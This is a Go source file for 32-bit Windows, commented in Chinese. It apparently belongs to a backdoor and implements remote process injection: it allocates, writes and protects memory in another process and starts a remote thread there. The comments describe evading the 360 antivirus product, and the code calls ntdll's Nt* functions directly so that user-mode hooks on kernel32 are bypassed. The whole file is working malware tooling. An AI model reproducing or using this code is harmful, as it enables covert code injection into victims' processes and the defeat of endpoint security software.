//go:build windows && !amd64

package main

// 非 amd64 的 Windows 构建（当前为 386）的注入/远程内存原语：
//   - 优先直调 ntdll 的 NtAllocate/NtWrite/NtRead/NtProtect/NtFree/NtCreateThreadEx；
//   - Nt 不可用/失败时退回 kernel32。
//
// 实测（360 14.0.1.1530）：386 后门向克隆的 360 镜像进程注入时，走
// VirtualAllocEx/WriteProcessMemory/VirtualProtectEx 后再 CreateRemoteThread 会被
// 拒绝（0xC0000022）；全链路直调 Nt 可完成（与 32 位 MSVC 测试工具一致）。

import (
	"fmt"
	"syscall"
	"unsafe"
)

var (
	injKernel32 = syscall.NewLazyDLL("kernel32.dll")

	injVirtualAllocEx     = injKernel32.NewProc("VirtualAllocEx")
	injVirtualFreeEx      = injKernel32.NewProc("VirtualFreeEx")
	injVirtualProtectEx   = injKernel32.NewProc("VirtualProtectEx")
	injWriteProcessMemory = injKernel32.NewProc("WriteProcessMemory")
	injReadProcessMemory  = injKernel32.NewProc("ReadProcessMemory")
	injCreateRemoteThread = injKernel32.NewProc("CreateRemoteThread")
	injWaitForSingle      = injKernel32.NewProc("WaitForSingleObject")
	injGetExitCodeThread  = injKernel32.NewProc("GetExitCodeThread")
	injFlushInstruction   = injKernel32.NewProc("FlushInstructionCache")

	injNtdll            = syscall.NewLazyDLL("ntdll.dll")
	injNtAlloc          = injNtdll.NewProc("NtAllocateVirtualMemory")
	injNtWrite          = injNtdll.NewProc("NtWriteVirtualMemory")
	injNtRead           = injNtdll.NewProc("NtReadVirtualMemory")
	injNtProtect        = injNtdll.NewProc("NtProtectVirtualMemory")
	injNtFree           = injNtdll.NewProc("NtFreeVirtualMemory")
	injNtCreateThreadEx = injNtdll.NewProc("NtCreateThreadEx")

	// 与 32 位 MSVC 实测工具一致：请求线程全权限，避免目标侧保护策略差异。
	injThreadAccess = uintptr(0x1FFFFF)
)

func winOpenProcess(pid uint32, access uint32) (syscall.Handle, error) {
	return syscall.OpenProcess(access, false, pid)
}

func winAllocRemote(h syscall.Handle, size uintptr, protect uint32) (uintptr, error) {
	base := uintptr(0)
	sz := size
	status, _, _ := injNtAlloc.Call(uintptr(h), uintptr(unsafe.Pointer(&base)), 0,
		uintptr(unsafe.Pointer(&sz)), uintptr(injMemCommit|injMemReserve), uintptr(protect))
	if status == 0 && base != 0 {
		return base, nil
	}
	addr, _, lastErr := injVirtualAllocEx.Call(uintptr(h), 0, size,
		injMemCommit|injMemReserve, uintptr(protect))
	if addr == 0 {
		return 0, fmt.Errorf("远程内存分配失败：%v（NtAllocate=0x%x）", lastErr, status)
	}
	return addr, nil
}

func winWriteRemote(h syscall.Handle, addr uintptr, data []byte) error {
	if len(data) == 0 {
		return nil
	}
	var wroteNt uintptr
	status, _, _ := injNtWrite.Call(uintptr(h), addr, uintptr(unsafe.Pointer(&data[0])),
		uintptr(len(data)), uintptr(unsafe.Pointer(&wroteNt)))
	if status == 0 && int(wroteNt) == len(data) {
		return nil
	}
	var written uintptr
	ok, _, lastErr := injWriteProcessMemory.Call(uintptr(h), addr,
		uintptr(unsafe.Pointer(&data[0])), uintptr(len(data)), uintptr(unsafe.Pointer(&written)))
	if ok == 0 {
		return fmt.Errorf("写入远程内存失败：%v（NtWrite=0x%x）", lastErr, status)
	}
	if int(written) != len(data) {
		return fmt.Errorf("写入远程内存不完整：%d/%d", written, len(data))
	}
	return nil
}

func winReadRemote(h syscall.Handle, addr uintptr, buf []byte) error {
	if len(buf) == 0 {
		return nil
	}
	var readNt uintptr
	status, _, _ := injNtRead.Call(uintptr(h), addr, uintptr(unsafe.Pointer(&buf[0])),
		uintptr(len(buf)), uintptr(unsafe.Pointer(&readNt)))
	if status == 0 && int(readNt) == len(buf) {
		return nil
	}
	var read uintptr
	ok, _, lastErr := injReadProcessMemory.Call(uintptr(h), addr,
		uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)), uintptr(unsafe.Pointer(&read)))
	if ok == 0 {
		return fmt.Errorf("读取远程内存失败：%v（NtRead=0x%x）", lastErr, status)
	}
	return nil
}

func winProtectRemote(h syscall.Handle, addr, size uintptr, protect uint32) (uint32, error) {
	base := addr
	sz := size
	var oldNt uint32
	status, _, _ := injNtProtect.Call(uintptr(h), uintptr(unsafe.Pointer(&base)),
		uintptr(unsafe.Pointer(&sz)), uintptr(protect), uintptr(unsafe.Pointer(&oldNt)))
	if status == 0 {
		return oldNt, nil
	}
	var old uint32
	ok, _, lastErr := injVirtualProtectEx.Call(uintptr(h), addr, size, uintptr(protect),
		uintptr(unsafe.Pointer(&old)))
	if ok == 0 {
		return 0, fmt.Errorf("修改远程内存保护失败：%v（NtProtect=0x%x）", lastErr, status)
	}
	return old, nil
}

func winFreeRemote(h syscall.Handle, addr, size uintptr) error {
	base := addr
	sz := size
	status, _, _ := injNtFree.Call(uintptr(h), uintptr(unsafe.Pointer(&base)),
		uintptr(unsafe.Pointer(&sz)), injMemRelease)
	if status == 0 {
		return nil
	}
	ok, _, lastErr := injVirtualFreeEx.Call(uintptr(h), addr, 0, injMemRelease)
	if ok == 0 {
		return fmt.Errorf("释放远程内存失败：%v（NtFree=0x%x）", lastErr, status)
	}
	return nil
}

func winCreateRemoteThread(h syscall.Handle, entry uintptr) (syscall.Handle, error) {
	// 先用 NtCreateThreadEx 直调：避免用户态 CreateRemoteThread 挂钩/拦截。
	var ntThread uintptr
	status, _, _ := injNtCreateThreadEx.Call(
		uintptr(unsafe.Pointer(&ntThread)), injThreadAccess, 0,
		uintptr(h), entry, 0, 0, 0, 0, 0, 0)
	if status == 0 && ntThread != 0 {
		return syscall.Handle(ntThread), nil
	}
	th, _, lastErr := injCreateRemoteThread.Call(uintptr(h), 0, 0, entry, 0, 0, 0)
	if th == 0 {
		return 0, fmt.Errorf("创建远程线程失败：%v（NtCreateThreadEx=0x%x）", lastErr, status)
	}
	return syscall.Handle(th), nil
}

func winWaitThread(th syscall.Handle, millis uint32) bool {
	r, _, _ := injWaitForSingle.Call(uintptr(th), uintptr(millis))
	return r == 0
}

func winThreadExitCode(th syscall.Handle) uint32 {
	var code uint32
	injGetExitCodeThread.Call(uintptr(th), uintptr(unsafe.Pointer(&code)))
	return code
}

func winFlushInstructionCache(h syscall.Handle) {
	injFlushInstruction.Call(uintptr(h), 0, 0)
}
